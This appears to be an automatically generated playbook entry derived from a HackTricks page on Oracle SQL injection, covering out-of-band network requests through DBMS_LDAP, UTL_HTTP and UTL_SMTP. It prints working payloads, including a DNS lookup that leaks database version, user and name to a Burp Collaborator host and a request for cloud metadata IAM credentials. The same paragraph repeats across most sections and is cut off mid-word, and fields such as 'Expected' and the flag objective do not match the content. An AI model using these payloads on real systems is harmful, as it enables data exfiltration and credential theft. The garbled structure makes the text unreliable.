# Oracle injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-666696FCF2AA9C34`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/oracle-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/oracle-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at Appsecco, Abhisek Datta, pointed me to https://github.com/MaksymBilenko/docker-oracle-12c that allowed me to setup an instance on a t2.large AWS Ubuntu machine and Docker. I ran the docker command with the --network="host" flag so that I could mimic Oracle as an native install with full network access, for the course of this blogpost.

## Concept

Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at Appsecco, Abhisek Datta, pointed me to https://github.com/MaksymBilenko/docker-oracle-12c that allowed me to setup an instance on a t2.large AWS Ubuntu machine and Docker. I ran the docker command with the --network="host" flag so that I could mimic Oracle as an native install with full network access, for the course of this blogpost.

## Objective

Reproduce the documented solution for Oracle injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SSRF
- Oracle packages that support a URL or a Hostname/Port Number specification
- Oracle packages that support a URL or a Hostname/Port Number specification (command 2)
- Oracle packages that support a URL or a Hostname/Port Number specification (command 3)

## Tools

nmap, docker

## Phases

### analysis: SSRF

Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at Appsecco, Abhisek Datta, pointed me to https://github.com/MaksymBilenko/docker-oracle-12c that allowed me to setup an instance on a t2.large AWS Ubuntu machine and

```bash
docker run -d --network="host" quay.io/maksymbilenko/oracle-12c
```

### analysis: Oracle packages that support a URL or a Hostname/Port Number specification

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk

Documented artifact:
SELECT DBMS_LDAP.INIT('scanme.nmap.org',22) FROM dual;
SELECT DBMS_LDAP.INIT('scanme.nmap.org',25) FROM dual;
SELECT DBMS_LDAP.INIT('scanme.nmap.org',80) FROM dual;
SELECT DBMS_LDAP.INIT('scanme.nmap.org',8080) FROM dual;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum"
...
SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual;
...
select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual;
...
select UTL_HTTP.request('http://scanme.nmap.org:22') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:8080') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:25') from dual;

### analysis: Oracle packages that support a URL or a Hostname/Port Number specification  (command 2)

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk

Documented artifact:
DECLARE c utl_smtp.connection;
BEGIN
c := UTL_SMTP.OPEN_CONNECTION('scanme.nmap.org',80,2);
END;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum"
...
SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual;
...
select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual;
...
select UTL_HTTP.request('http://scanme.nmap.org:22') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:8080') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:25') from dual;

### analysis: Oracle packages that support a URL or a Hostname/Port Number specification  (command 3)

In order to find any packages and functions that support a host and port specification, I ran a Google search on the Oracle Database Online Documentation. Specifically, The search returned the following results (not all can be used to perform outbound network) DBMS\_NETWORK\_ACL\_ADMIN UTL\_SMTP DBMS\_XDB DBMS\_SCHEDULER DBMS\_XDB\_CONFIG DBMS\_AQ UTL\_MAIL DBMS\_AQELM DBMS\_NETWORK\_ACL\_UTILITY DBMS\_MGD\_ID\_UTL UTL\_TCP DBMS\_MGWADM DBMS\_STREAMS\_ADM UTL\_HTTP This crude search obviously sk

Documented artifact:
DECLARE c utl_smtp.connection;
BEGIN
c := UTL_SMTP.OPEN_CONNECTION('scanme.nmap.org',8080,2);
END;

**Expected:** site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum"
...
SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.'||(select name from V$database)||'.'||'d4iqio0n80d5j4yg7mpu6oeif9l09p.burpcollaborator.net',80) FROM dual;
...
select UTL_HTTP.request('http://{target_ip}/latest/meta-data/iam/security-credentials/adminrole') from dual;
...
select UTL_HTTP.request('http://scanme.nmap.org:22') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:8080') from dual;
select UTL_HTTP.request('http://scanme.nmap.org:25') from dual;

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/oracle-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/oracle-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
